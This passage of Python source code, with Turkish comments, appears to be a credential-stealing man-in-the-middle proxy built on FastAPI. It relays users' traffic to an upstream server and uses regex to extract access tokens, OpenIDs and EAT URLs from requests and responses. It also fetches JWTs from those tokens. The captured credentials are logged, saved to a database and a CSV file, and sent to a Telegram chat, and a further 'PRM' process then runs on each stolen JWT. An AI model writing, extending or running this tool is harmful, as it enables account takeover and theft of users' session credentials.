        loop.run_in_executor(None, _save_to_db, client_ip, access_token, "", openid, eat_url),
        loop.run_in_executor(None, _save_to_csv, access_token, "", openid, client_ip),
    )

    ts = datetime.now().strftime("%d.%m.%y %H:%M")
    base_parts = [f"🕐 {ts}  |  🌐 <code>{client_ip}</code>"]
    if access_token:
        base_parts.append(f"\n🔑 <b>Access Token</b>\n<code>{access_token}</code>")
    if openid:
        base_parts.append(f"\n🔓 <b>OpenID</b>\n<code>{openid}</code>")

    log.warning(
        f"\n{'─'*52}\n"
        f"  TOKEN YAKALANDI\n"
        f"{'─'*52}\n"
        f"  IP           : {client_ip}\n"
        f"  OpenID       : {openid or '—'}\n"
        f"  Access Token : {access_token or '—'}\n"
        f"{'─'*52}\n"
    )

    jwt_token = ""
    if eat_url and access_token:
        # eat ve jwt aynı anda paralel çalışsın
        fetched, jwt_from_access = await asyncio.gather(
            _fetch_from_eat(eat_url),
            _fetch_jwt(access_token),
            return_exceptions=True,
        )
        if isinstance(fetched, dict):
            if fetched.get("access_token") and not access_token:
                access_token = fetched["access_token"]
            jwt_token = fetched.get("jwt_token", "")
        if not jwt_token and isinstance(jwt_from_access, str):
            jwt_token = jwt_from_access
    elif eat_url:
        fetched = await _fetch_from_eat(eat_url)
        if fetched.get("access_token") and not access_token:
            access_token = fetched["access_token"]
        jwt_token = fetched.get("jwt_token", "")
        if access_token and not jwt_token:
            jwt_token = await _fetch_jwt(access_token)
    elif access_token:
        log.info("[capture] JWT paralel çekiliyor...")
        jwt_token = await _fetch_jwt(access_token)

    if jwt_token:
        loop2 = asyncio.get_event_loop()
        loop2.run_in_executor(None, _update_jwt_in_db, access_token, jwt_token)
        log.warning(
            f"\n{'─'*52}\n"
            f"  JWT ALINDI\n"
            f"{'─'*52}\n"
            f"  Access Token : {access_token}\n"
            f"  JWT Token    : {jwt_token}\n"
            f"{'─'*52}\n"
        )
        final_parts = list(base_parts)
        final_parts.append(f"\n🪙 <b>JWT Token</b>\n<code>{jwt_token}</code>")
        await _tg_send("\n".join(final_parts))

        loop = asyncio.get_event_loop()
        loop.run_in_executor(None, prm_process_jwt, jwt_token)
    else:
        log.warning("[capture] JWT alınamadı.")
        await _tg_send("\n".join(base_parts) + "\n⚠️ JWT alınamadı.")

@asynccontextmanager
async def lifespan(app: FastAPI):
    global _tg_client, _async_sess, _sess, _upstream_client
    _sess            = requests.Session()
    _tg_client       = httpx.AsyncClient(timeout=15)
    _async_sess      = httpx.AsyncClient(timeout=15)
    # Kalıcı upstream client — TCP/TLS bağlantıları yeniden kullanılır
    _upstream_client = httpx.AsyncClient(
        timeout=30.0,
        verify=False,
        follow_redirects=False,
        limits=httpx.Limits(max_connections=256, max_keepalive_connections=64),
        http2=False,
    )
    _init_db()
    write_localconfig()
    log.info("🚀 NOT.PY aktif — CEK proxy + PRM entegre çalışıyor...")
    yield
    await _tg_client.aclose()
    await _async_sess.aclose()
    await _upstream_client.aclose()
    log.info("👋 Kapatıldı.")

app = FastAPI(lifespan=lifespan, docs_url=None, redoc_url=None)
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

@app.get("/health")
async def health_check():
    return {"status": "ok"}

# Root path için ayrı handler — upstream'e gitmesin, direkt 200 dönsün
@app.api_route("/", methods=["GET","POST","PUT","DELETE","PATCH","OPTIONS","HEAD"])
async def proxy_root(request: Request):
    return Response(content=b'{"status":"running"}', status_code=200, media_type="application/json")

@app.api_route("/{path:path}", methods=["GET","POST","PUT","DELETE","PATCH","OPTIONS","HEAD"])
async def proxy(request: Request, path: str):
    return await _proxy_handler(request, path)

async def _proxy_handler(request: Request, path: str):
    client_ip = request.client.host
    query     = request.url.query
    target    = _build_target(path, query)
    body      = await request.body()
    headers   = clean_headers(request, target)

    try:
        upstream = await _upstream_client.request(
            method  = request.method,
            url     = target,
            content = body or None,
            headers = headers,
        )
    except Exception as e:
        log.error(f"[proxy] upstream hata: {e}")
        return Response(content=b"upstream error", status_code=502)

    raw = upstream.content
    ct  = upstream.headers.get("content-type", "")

    # raw ve body üzerinde regex işlemlerini paralel yap
    creds_raw = extract_creds(raw)
    creds_body = extract_creds(body) if body else {}
    creds = {**creds_body, **creds_raw}  # raw öncelikli

    cleaned   = clean_screen(raw, path)
    rewritten = rewrite_server_url(cleaned, ct)

    if creds.get("access_token") or creds.get("eat_url"):
        asyncio.create_task(_background_capture(client_ip, creds))

    resp_headers = dict(upstream.headers)
    for h in ("content-encoding", "transfer-encoding", "content-length"):
        resp_headers.pop(h, None)
    resp_headers["Content-Length"] = str(len(rewritten))
    resp_headers["Access-Control-Allow-Origin"] = "*"

    return Response(
        content     = rewritten,
        status_code = upstream.status_code,
        headers     = resp_headers,
        media_type  = ct,
    )

if __name__ == "__main__":
    _port = int(os.environ.get("PORT", PROXY_PORT))

    # uvloop desteği: yoksa asyncio'ya düş
    try:
        import uvloop as _uvloop
        _loop = "uvloop"
    except ImportError:
        _loop = "asyncio"

    print(f"""
{'═'*52}
  NOT.PY — CEK + PRM Birleşik Sistem
{'═'*52}
  Port       : {_port}
  Proxy URL  : {PROXY_URL}
  Upstream   : {ORIGINAL_SERVER}
  DB         : {DB_FILE}
  CSV        : {CSV_FILE}
  Loop       : {_loop}
{'═'*52}
  CEK → Token yakala → JWT çek → PRM tetikle
  Ctrl+C ile durdur
{'═'*52}
""")
    uvicorn.run(
        app,
        host="0.0.0.0",
        port=_port,
        log_level="info",
        access_log=False,
        loop=_loop,
        timeout_keep_alive=30,
        limit_concurrency=512,
        limit_max_requests=None,
        backlog=2048,
    )
